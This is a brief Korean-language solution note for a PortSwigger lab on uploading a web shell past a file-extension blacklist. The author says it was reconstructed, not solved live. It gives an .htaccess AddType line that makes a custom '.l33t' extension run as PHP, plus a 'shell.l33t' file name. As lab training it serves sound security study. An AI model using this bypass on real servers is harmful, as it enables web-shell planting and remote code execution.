# 확장자 블랙리스트를 우회한 웹 셸 업로드

- 원문: [Lab](https://portswigger.net/web-security/file-upload/lab-file-upload-web-shell-upload-via-extension-blacklist-bypass)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

확장자 블랙리스트를 우회한 웹 셸 업로드.

## 풀이

`.htaccess`로 새 확장자를 PHP로 처리하게 하거나 대체 확장자 사용.

```
.htaccess:  AddType application/x-httpd-php .l33t
shell.l33t
```

## 포인트

- 블랙리스트는 우회 확장자/설정 파일로 뚫린다.
